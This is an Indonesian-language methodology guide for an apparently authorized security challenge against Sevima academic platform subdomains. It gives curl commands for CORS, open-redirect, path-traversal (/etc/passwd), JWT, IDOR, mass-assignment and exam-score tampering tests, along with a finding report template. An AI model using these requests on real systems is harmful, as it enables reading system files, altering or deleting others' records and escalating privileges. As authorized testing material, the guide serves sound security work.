# SSC 2026 — Panduan Hunting Step by Step
# Sevima Security Challenge | Juli 2026
# Authorized Lab: *.ssc.sevimaplatform.com

## TARGET PRIORITAS
```
#1 sso.ssc.sevimaplatform.com       → Auth, JWT, OAuth
#2 api-edlink.ssc.sevimaplatform.com → REST API, IDOR, CORS
#3 edlink.ssc.sevimaplatform.com     → Upload, XSS, IDOR
#4 cbt.ssc.sevimaplatform.com        → Business Logic
#5 universitas-a/b.*                 → Cross-tenant isolation
```

---

# FASE 1: BLACK BOX (1-7 Juli 2026)
# Belum ada login. Fokus: recon + unauthenticated vuln.

---

## LANGKAH 1 — Recon Pasif Semua Target

### Jalankan AnarkisHunter recon:
```bash
# Jalankan satu per satu, simpan hasilnya
python webpentest.py --url https://sso.ssc.sevimaplatform.com --recon --format html json
python webpentest.py --url https://api-edlink.ssc.sevimaplatform.com --recon --format html json
python webpentest.py --url https://edlink.ssc.sevimaplatform.com --recon --format html json
python webpentest.py --url https://cbt.ssc.sevimaplatform.com --recon --format html json
python webpentest.py --url https://universitas-a.ssc.sevimaplatform.com --recon --format html json
python webpentest.py --url https://universitas-b.ssc.sevimaplatform.com --recon --format html json
```

### Yang dicari dari recon:
- Framework/teknologi apa? (Laravel, Django, Next.js, dll)
- Versi server (bisa ada CVE)
- Endpoint yang muncul di JS files
- Token atau API key yang hardcoded di JS
- Konfigurasi SSL yang lemah
- robots.txt yang expose endpoint sensitif

---

## LANGKAH 2 — HTTP Security Headers Audit (Easy Low/Medium)

### Jalankan:
```bash
python modules/vuln/vuln_headers.py --url https://sso.ssc.sevimaplatform.com
python modules/vuln/vuln_headers.py --url https://api-edlink.ssc.sevimaplatform.com
python modules/vuln/vuln_headers.py --url https://edlink.ssc.sevimaplatform.com
python modules/vuln/vuln_headers.py --url https://cbt.ssc.sevimaplatform.com
```

### Headers yang dicari (hilang = temuan valid):
- Content-Security-Policy
- Strict-Transport-Security (HSTS)
- X-Frame-Options
- X-Content-Type-Options
- Referrer-Policy

### Cara manual (curl):
```bash
curl -I https://sso.ssc.sevimaplatform.com
curl -I https://api-edlink.ssc.sevimaplatform.com
```

---

## LANGKAH 3 — CORS Misconfiguration Test (Potensi High/Critical)

### Kenapa penting:
API platform akademik sering salah konfigurasi CORS.
Jika berhasil: attacker bisa baca data mahasiswa dari domain lain.

### Test manual (WAJIB coba ini dulu):
```bash
# Test 1: Apakah menerima sembarang origin?
curl -s -I \
  -H "Origin: https://evil-hacker.com" \
  -H "Access-Control-Request-Method: GET" \
  https://api-edlink.ssc.sevimaplatform.com/api/

# Cek response: apakah ada?
# Access-Control-Allow-Origin: https://evil-hacker.com  ← VULNERABLE!
# Access-Control-Allow-Origin: *                         ← VULNERABLE!
# Access-Control-Allow-Credentials: true                 ← CRITICAL jika kombinasi dgn above

# Test 2: Null origin
curl -s -I \
  -H "Origin: null" \
  https://api-edlink.ssc.sevimaplatform.com/api/

# Test 3: Subdomain bypass
curl -s -I \
  -H "Origin: https://evil.ssc.sevimaplatform.com" \
  https://api-edlink.ssc.sevimaplatform.com/api/
```

### Jalankan dengan AnarkisHunter:
```bash
python modules/vuln/vuln_cors_deep.py --url https://api-edlink.ssc.sevimaplatform.com
python modules/vuln/vuln_cors_deep.py --url https://sso.ssc.sevimaplatform.com
```

---

## LANGKAH 4 — Open Redirect Test (Potensi Medium)

### Kenapa penting di SSO:
SSO/login page sering punya parameter redirect.
Jika tidak divalidasi = phishing vector.

### Test manual:
```bash
# Buka di browser, perhatikan apakah di-redirect ke evil.com
https://sso.ssc.sevimaplatform.com/login?redirect=https://google.com
https://sso.ssc.sevimaplatform.com/login?next=https://google.com
https://sso.ssc.sevimaplatform.com/auth?return_url=https://google.com
https://sso.ssc.sevimaplatform.com/logout?redirect=https://google.com

# Bypass attempts jika ada filter:
https://sso.ssc.sevimaplatform.com/login?redirect=//evil.com
https://sso.ssc.sevimaplatform.com/login?redirect=https:evil.com
https://sso.ssc.sevimaplatform.com/login?redirect=/\evil.com
```

### Jalankan dengan AnarkisHunter:
```bash
python modules/vuln/vuln_redirect.py --url https://sso.ssc.sevimaplatform.com
```

---

## LANGKAH 5 — API Endpoint Discovery (Foundation untuk IDOR nanti)

### Cari endpoint dari JS files:
```bash
python modules/recon/recon_js.py --url https://edlink.ssc.sevimaplatform.com
python modules/recon/recon_js.py --url https://sso.ssc.sevimaplatform.com
python modules/recon/recon_js.py --url https://cbt.ssc.sevimaplatform.com
```

### Test endpoint umum (tanpa login):
```bash
# Coba akses endpoint API tanpa token
curl -s https://api-edlink.ssc.sevimaplatform.com/api/
curl -s https://api-edlink.ssc.sevimaplatform.com/api/v1/
curl -s https://api-edlink.ssc.sevimaplatform.com/api/v1/users
curl -s https://api-edlink.ssc.sevimaplatform.com/api/v1/students
curl -s https://api-edlink.ssc.sevimaplatform.com/api/v1/courses

# Kalau dapat response data (bukan 401/403) = CRITICAL! unauthenticated access
```

### Dir bruteforce untuk endpoint tersembunyi:
```bash
python webpentest.py --url https://api-edlink.ssc.sevimaplatform.com --scan
python webpentest.py --url https://sso.ssc.sevimaplatform.com --scan
```

---

## LANGKAH 6 — GraphQL Introspection (Potensi Info Disclosure / High)

### Test:
```bash
# Cek apakah GraphQL ada dan introspection enabled
curl -s -X POST \
  -H "Content-Type: application/json" \
  -d '{"query": "{__schema{types{name}}}"}' \
  https://api-edlink.ssc.sevimaplatform.com/graphql

curl -s -X POST \
  -H "Content-Type: application/json" \
  -d '{"query": "{__schema{types{name}}}"}' \
  https://edlink.ssc.sevimaplatform.com/graphql

# Cek juga di /api/graphql, /v1/graphql
```

### Kalau dapat response schema = temukan:
- Semua tipe data yang ada (User, Student, Grade, dll)
- Semua query/mutation yang tersedia
- Field yang bisa diakses

---

## LANGKAH 7 — Information Disclosure & Error Messages

### Trigger error untuk lihat stack trace:
```bash
# Kirim request aneh untuk trigger error
curl -s "https://api-edlink.ssc.sevimaplatform.com/api/v1/users/INVALID"
curl -s "https://api-edlink.ssc.sevimaplatform.com/api/v1/../../../etc/passwd"
curl -s -X POST -H "Content-Type: application/json" \
  -d '{"invalid": null, "break": "me"}' \
  https://api-edlink.ssc.sevimaplatform.com/api/v1/login

# Cari: framework name, file paths, query strings, version info di response
```

### Jalankan:
```bash
python modules/vuln/vuln_error.py --url https://api-edlink.ssc.sevimaplatform.com
python modules/vuln/vuln_exposure.py --url https://sso.ssc.sevimaplatform.com
```

---

## LANGKAH 8 — Cross-Tenant Test (Potensi CRITICAL)

### Ini yang paling berharga di platform multi-tenant!

### Konsep:
SEVIMA melayani 1300+ kampus. Jika ada bug isolasi tenant,
user kampus A bisa baca data kampus B = CRITICAL

### Test (Black Box):
```bash
# Coba akses resource univ-b dari context univ-a
curl -s "https://universitas-a.ssc.sevimaplatform.com/api/students" \
  -H "X-University-ID: universitas-b"

curl -s "https://universitas-a.ssc.sevimaplatform.com/api/students" \
  -H "X-Tenant: universitas-b"

# Path traversal antar tenant
curl -s "https://universitas-a.ssc.sevimaplatform.com/../universitas-b/api/students"
curl -s "https://universitas-a.ssc.sevimaplatform.com/api/universitas-b/students"
```

---

# FASE 2: GREY BOX (8-31 Juli 2026)
# Setelah dapat credential via email (7 Juli).
# Fokus: authenticated checks, IDOR, JWT, Business Logic.

---

## LANGKAH 9 — JWT Token Analysis (Potensi Critical)

### Setelah login, ambil JWT dari:
- Browser DevTools → Application → LocalStorage / Cookies
- Burp Suite intercept

### Decode dan analisis:
```bash
# Decode JWT (tanpa library)
# JWT = header.payload.signature (base64)
echo "eyJhbGci..." | cut -d. -f1 | base64 -d  # header
echo "eyJhbGci..." | cut -d. -f2 | base64 -d  # payload

# Jalankan JWT attack
python modules/exploit/exploit_jwt.py \
  --url https://sso.ssc.sevimaplatform.com \
  --token "eyJhbGciOiJIUzI1NiJ9..."
```

### Yang dicek:
1. Algorithm: HS256, RS256, atau "none"?
2. Payload: ada field role/isAdmin/userId?
3. Expired? Token lama masih diterima?
4. None algorithm attack: ubah alg ke "none", hapus signature
5. Weak secret: coba bruteforce dengan wordlist

---

## LANGKAH 10 — IDOR Testing (Potensi Critical/High)

### IDOR = Insecure Direct Object Reference
### Akses resource orang lain hanya dengan ganti ID

### Setup: Login dengan 2 akun berbeda!
- Akun A: mahasiswa biasa
- Akun B: mahasiswa lain (atau buat 2 akun)

### Test dengan AnarkisHunter:
```bash
python modules/exploit/exploit_idor.py \
  --url https://api-edlink.ssc.sevimaplatform.com/api/v1/users \
  --id-range 1-500 \
  --cookie "session=COOKIE_AKUN_A"
```

### Test manual (Burp Suite atau curl):
```bash
# Login sebagai user A, catat ID kamu (misal: 1042)
# Ganti ID ke user lain

# Test GET - baca data orang lain
curl -s "https://api-edlink.ssc.sevimaplatform.com/api/v1/students/1041" \
  -H "Authorization: Bearer TOKEN_AKUN_A"

# Test PUT - ubah data orang lain!
curl -s -X PUT \
  "https://api-edlink.ssc.sevimaplatform.com/api/v1/students/1041" \
  -H "Authorization: Bearer TOKEN_AKUN_A" \
  -H "Content-Type: application/json" \
  -d '{"name": "hacked"}'

# Test DELETE - hapus resource orang lain
curl -s -X DELETE \
  "https://api-edlink.ssc.sevimaplatform.com/api/v1/students/1041" \
  -H "Authorization: Bearer TOKEN_AKUN_A"
```

### Endpoint IDOR yang paling sering ada di platform akademik:
```
GET  /api/v1/students/{id}          → data profil mahasiswa
GET  /api/v1/grades/{id}            → nilai
GET  /api/v1/courses/{id}/students  → daftar mahasiswa di kelas
GET  /api/v1/invoices/{id}          → tagihan (CRITICAL kalau ada!)
GET  /api/v1/transcripts/{id}       → transkrip nilai
PUT  /api/v1/profile/{id}           → update profil orang lain
GET  /api/v1/assignments/{id}       → tugas orang lain
POST /api/v1/exams/{id}/submit      → submit jawaban atas nama orang lain
```

---

## LANGKAH 11 — Broken Access Control / Privilege Escalation

### Test akses endpoint admin sebagai user biasa:
```bash
# Endpoint yang biasanya hanya untuk admin/dosen
curl -s "https://api-edlink.ssc.sevimaplatform.com/api/v1/admin/users" \
  -H "Authorization: Bearer TOKEN_MAHASISWA"

curl -s "https://api-edlink.ssc.sevimaplatform.com/api/v1/admin/settings" \
  -H "Authorization: Bearer TOKEN_MAHASISWA"

curl -s "https://api-edlink.ssc.sevimaplatform.com/api/v1/lecturers/grades/set" \
  -H "Authorization: Bearer TOKEN_MAHASISWA"
```

### Mass Assignment (ubah role sendiri):
```bash
curl -s -X PUT \
  "https://api-edlink.ssc.sevimaplatform.com/api/v1/profile" \
  -H "Authorization: Bearer TOKEN_MAHASISWA" \
  -H "Content-Type: application/json" \
  -d '{"name": "Test", "role": "admin", "is_verified": true, "gpa": 4.0}'
```

### Jalankan:
```bash
python modules/exploit/exploit_mass.py \
  --url https://api-edlink.ssc.sevimaplatform.com/api/v1/profile \
  --cookie "session=..."
```

---

## LANGKAH 12 — CBT Business Logic (Potensi High)

### Setelah dapat akses ke platform CBT:

### Test 1: Akses soal sebelum ujian dimulai
```bash
# Coba GET soal exam yang belum dibuka
curl -s "https://cbt.ssc.sevimaplatform.com/api/exam/EXAM_ID/questions" \
  -H "Authorization: Bearer TOKEN"
```

### Test 2: Submit jawaban setelah waktu habis
```bash
# Intercept submit, ubah timestamp di request
curl -s -X POST \
  "https://cbt.ssc.sevimaplatform.com/api/exam/EXAM_ID/submit" \
  -H "Authorization: Bearer TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"answers": [...], "submitted_at": "2026-07-08T00:00:00Z"}'
```

### Test 3: Manipulasi skor langsung via API
```bash
curl -s -X POST \
  "https://cbt.ssc.sevimaplatform.com/api/exam/EXAM_ID/score" \
  -H "Authorization: Bearer TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"score": 100, "student_id": MY_ID}'
```

---

# CARA DOKUMENTASI TEMUAN

## Format laporan yang benar untuk SSC 2026:

```
JUDUL: [Tipe Vuln] - [Lokasi Singkat]
Contoh: IDOR - Akses Data Mahasiswa Lain via /api/v1/students/{id}

SEVERITY: Critical / High / Medium / Low
CONFIDENCE: Confirmed

DESKRIPSI:
[Jelaskan apa vulnnya dan dampaknya]

LANGKAH REPRODUKSI:
1. Login sebagai User A (student@univ.ac.id)
2. Ambil token dari response login
3. Kirim request: GET /api/v1/students/1041
   dengan header: Authorization: Bearer <token_user_A>
4. Observe: response menampilkan data pribadi User B

BUKTI (Screenshot/Request-Response):
REQUEST:
  GET /api/v1/students/1041 HTTP/1.1
  Host: api-edlink.ssc.sevimaplatform.com
  Authorization: Bearer eyJhbG...

RESPONSE:
  HTTP/1.1 200 OK
  {"id": 1041, "name": "User B", "nim": "12345678", ...}

DAMPAK:
  Attacker bisa baca/ubah data pribadi semua mahasiswa

REKOMENDASI:
  Implementasi authorization check: pastikan student_id di JWT
  sama dengan resource yang diakses.
```

---

# TOOLS YANG DIBUTUHKAN

## Sudah ada di komputer:
- AnarkisHunter (sudah siap)
- curl (built-in Windows/WSL)

## Install tambahan (sangat recommended):
```bash
# Burp Suite Community (GRATIS) - wajib untuk grey box!
# Download: https://portswigger.net/burp/communitydownload

# jwt_tool untuk JWT attacks
pip install jwt_tool

# ffuf untuk fuzzing cepat
# Download dari: https://github.com/ffuf/ffuf/releases

# httpx untuk quick probing
pip install httpx
```

---

# JADWAL KERJA REKOMENDASI

## Hari 1-2 (3-4 Juli): Recon semua target
  - Jalankan AnarkisHunter recon semua 6 target
  - Catat teknologi, endpoint, struktur URL
  - Cek security headers (easy Low findings)

## Hari 3-4 (5-6 Juli): Unauthenticated checks
  - CORS test semua target (prioritas api-edlink)
  - Open redirect test (prioritas sso)
  - API endpoint discovery
  - GraphQL introspection test
  - Error disclosure test

## Hari 5-7 (7 Juli): Persiapan Grey Box
  - Tunggu email credential dari panitia
  - Setup Burp Suite
  - Review semua temuan Black Box
  - Submit temuan Black Box yang valid

## Hari 8-14 (8-14 Juli): Grey Box - Auth
  - JWT analysis dan attack
  - Mass assignment
  - Privilege escalation

## Hari 15-25 (15-25 Juli): Grey Box - IDOR & Logic
  - IDOR testing semua endpoint
  - CBT business logic
  - Cross-tenant isolation
  - File upload testing

## Hari 26-31 (26-31 Juli): Polish & Submit
  - Dokumentasi semua temuan
  - Verifikasi ulang semua PoC
  - Submit ke portal SSC 2026
